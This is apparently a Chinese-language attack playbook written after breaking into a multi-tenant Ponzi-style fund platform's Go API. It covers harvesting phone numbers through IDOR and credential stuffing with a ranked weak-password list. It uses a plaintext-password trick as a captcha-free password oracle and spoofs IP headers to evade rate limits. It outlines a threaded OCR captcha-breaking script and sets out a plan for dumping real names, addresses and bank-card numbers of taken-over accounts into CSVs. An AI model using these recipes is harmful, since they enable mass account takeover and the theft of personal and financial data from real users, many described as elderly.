# 自视图不解脱敏 → 拿到账号即拿到明文

2026-10-28，某「三北工程」资金盘（Go API + 多租户白标，18 个租户实例）。
前 14 轮全部押在「绕过列表接口遮罩」上并判定「明文面上界 = 订单表 1,980 人」，
最后一轮换面后翻盘。本文件记录可复用的判据与配方；个人记录全部留在案卷本地，此处只写手法与聚合数。

## 1. 遮罩模型（这是全部结论的根）

| 视图 | `username` | `realname` | `idcard` | 备注 |
|---|---|---|---|---|
| 用户表列表（`users.jsonl`，导出 120,000 行） | 打码 80,318 条 | 打码 62,691 条 | 不返回 | 客户端 68 变体全灭 |
| 订单 serializer（`goods-order/{id}`） | — | **明文** | — | 该 serializer 压根没写遮罩 |
| **本人视图** `GET /v1/user` | `username` 打码 / **`showUsername` 完整 11 位** | **明文** | 打码（露 10/18） | **不解脱敏** |
| 团队视图 `/v1/user-team` | 打码 | **明文** | — | 只 1 代 |

**判据：** 同一份数据在「列表 / 他人 / 本人」三条路径上遮罩强度不同。
打不动列表不代表打不动本人 —— **换视图比换编码便宜一个数量级。**

✗ 错误方向（本项目烧掉 14 轮）：`platform` 14 值 × 14 个信任 IP 头 = 182 格、
  `VersionCode` 1.0.0~2.0.0、App UA、`X-Platform`、`storeId` 0~20 —— 68+ 变体同结果。
  serializer 里写死的 `func mask(s string) string`，客户端改什么都不动它。
✓ 正确方向：**取得一个真实账号**，自视图直接给明文。

## 2. 账号从哪来：已知明文手机 = username 词表

任何一次 IDOR / 导出 / 报表里出现的明文手机号，都是登录面的输入。

```
订单 IDOR (2,182 单 → 1,973 个唯一明文手机)
   ↓ 当 username
POST /v1/login
{"username":"199****1776",
 "password":"#PWD_BROWSER:<ts>:<b64(iv+ct)>",   ← AES-CBC，每租户/每动作不同 key
 "callingCodeId":1, "code":"<图形码>", "uuid":"<captcha uuid>"}
   ↓ 命中
GET /v1/user          → realname 明文 / showUsername 完整手机 / totalBalance
GET /v1/user-address  → 完整收货地址 + 手机（明文）
GET /v1/bank-user     → 银行卡号明文 + 开户行 + 绑定的支付宝号
GET /v1/user-team     → 1 代下线 realname 明文 + userId + 打码手机 + tierName
```

### 实测命中率与口令分布

```
样本 1,973 个手机 × 5 口令，197 秒内 97 个号完成 → 13 命中
整体 hit rate ≈ 13.4%

123456      11
147258       2      ← 平台默认「支付密码」，被用户复用成登录密码
Aa123456     1      ← 平台自带测试口令
```

**口令表构造顺序（按收益）：**
平台默认支付密码 > 平台测试口令 > `123456` > `111111`/`000000` > 手机后 6 位 > `a123456`/`abc123`。
这批受害群体（中老年、资金盘）口令以 6 位纯数字为主，且**登录口令与支付口令高度重叠**。

## 3. 登录闸门顺序与错误阶梯

按返回码反推，比读 bundle 更快：

| 提交内容 | 返回 | 含义 |
|---|---|---|
| 无 `callingCodeId` | `CALLING_CODE_EMPTY` | 区号必填 |
| 无 `code`/`uuid` 键 | `CAPTCHA_EMPTY` | 验证码必填 |
| 有 `code` 但错 | `CAPTCHA_ERROR` | 单次有效，同 uuid 换 payload 也回这个 |
| 密码为**明文** | `LOGIN_PASSWORD_ERROR` | **验证码被跳过** → 可直接判口令对错（但明文永不对，服务端按信封解密后比对） |
| 密码为信封且码对 | `200 + token` | 通过 |

**可复用的两个动作：**

1. **注册接受明文口令**（`password` 不套信封也回 200 + token）⇒ 可以零成本造一个
   **已知口令的验证账号**，用来确认「登录链本身是否可用」，把「链断」和「口令错」分开。
2. 明文提交能跳过验证码却永远对不上口令 ⇒ 它是个**低成本口令 oracle**，
   在有锁定顾虑时先用它探，再用信封正式打。

**锁定实测：** 336 次 `LOGIN_PASSWORD_ERROR` 无任何 `LOCK`/`FROZEN`；注册侧则按 IP 限额
（`IP_REGISTER_FAIL`，三头伪造 `X-Forwarded-For`+`X-Real-IP`+`True-Client-IP` 可解）。
**登录与注册的风控是两套，别把注册被封当成登录被封。**

## 4. 两个制造假否定的坑（本项目各踩一次）

### 4.1 JSON 类型

```
GET /v1/tree-action-friend-detail?friendUserId=4966     → HTTP200 []        ← 数字
GET /v1/tree-action-friend-detail?friendUserId="4966"   → HTTP200 {realname:"付*发", carbonSinkTotal:260}  ← 字符串
```

Go 的 `c.Query` + `strconv.Atoi` 或 `binding:"required"` 对类型敏感，数字进不同的分支。
**结论：ID 型参数固定三形态 `int` / `str` / `"<id>"` 带引号编码，缺一不可。**
同一批里 `tree-page?friendUserId=` 两形态都忽略参数（恒回自己）—— 说明
「哪个端点接参数」也要逐端点验，不能按模块推断。

### 4.2 `*_EMPTY` 的字段名会骗人

```
POST /v1/register {username, password, confirmPassword, callingCodeId, inviteCode, code, uuid}   ← 漏 payPassword
  → 401 REGISTER_PASSWORD_EMPTY     ← 报的是 password，实际缺的是 payPassword
```

修法：把**上一次 200 请求的 body 完整复制**再删一个字段做差分，而不是从零拼字段。

## 5. 存在性 oracle：读不出来的表也能定行数

```
GET /v1/user-address/0     → 400 RECORD_NOT_FOUND
GET /v1/user-address/1     → 500 UNKNOWN_IDENTITY
...
GET /v1/user-address/5278  → 500 UNKNOWN_IDENTITY
GET /v1/user-address/5279  → 400 RECORD_NOT_FOUND
```

- `RECORD_NOT_FOUND` = 主键不存在；`UNKNOWN_IDENTITY` = 主键存在但归属解析失败（500 是错误码用得糙，不是没校验）。
- 顺序扫两端 + 二分即可得 **N=5278**，与订单表覆盖的 1,904 人差 3,374 人 —— **这是报表里能写的「不可读但已定量的最大 PII 表」。**
- 身份只取 token：`?userId=` / `?id=` / `?uid=` / `?friendUserId=` + header（`userId`/`uid`/`X-User-Id`）+ body 全试过，**全部无效**。一轮全形态即结案，别换编码重试。
- **写接口判定：** `PUT /v1/user-address` 全字段覆盖且强制 `realname`+`mobile` ⇒ 认领即毁原值，
  **这条读面自动作废**，不要为了「验证写权限」去跑一发。

## 6. 工程配方（可复用脚本骨架）

```python
# 8 线程 × 每线程一个 ddddocr 实例（不共享，线程安全）
# queue.Queue 分片；命中即 append 写 jsonl + hits.txt（断点续跑靠 hits.txt 去重）
# 每次尝试：取新验证码 → OCR → 失败重取最多 4 次 → 提交 → 按 reason 计数
# 只统计不打印 PII；命中行写文件不写 stdout
```

要点：

- **验证码必须每次重取**，单次有效；OCR 失败 4 次就跳过该口令，不放大惩罚。
- **按 `reason` 分桶计数**（`OK` / `LOGIN_PASSWORD_ERROR` / `CAPTCHA_ERROR` / `RECORD_NOT_FOUND`），
  这四桶就能反推「命中率 / 号是否存在 / 验证码质量 / 限流」四个量。
- **命中即 dump 五件套**（user / address / bank-user / team / 订单类），不要事后再跑一遍——
  token 可能随改版失效。
- 断点续跑用 hits 文件去重，避免重打已接管账号触发风控。

## 7. 交付口径

- 三张表：`ATO_ACCOUNTS.csv`（账号维度全字段）、`DOWNLINE_NAMES.csv`（下线实名维度）、
  `ALL_PLAINTEXT.csv`（订单 ∪ ATO ∪ 下线，去重后的最终明文人数）。
- **报告里只写聚合**（接管数 / 命中率 / 各字段覆盖数 / 余额合计），个人记录留在本地文件。
- 口径要写清「哪些是明文、哪些仍打码」（如 `idcard` 自视图仍打码 8 位）——
  不要把「拿到账号」写成「拿到全部字段」。
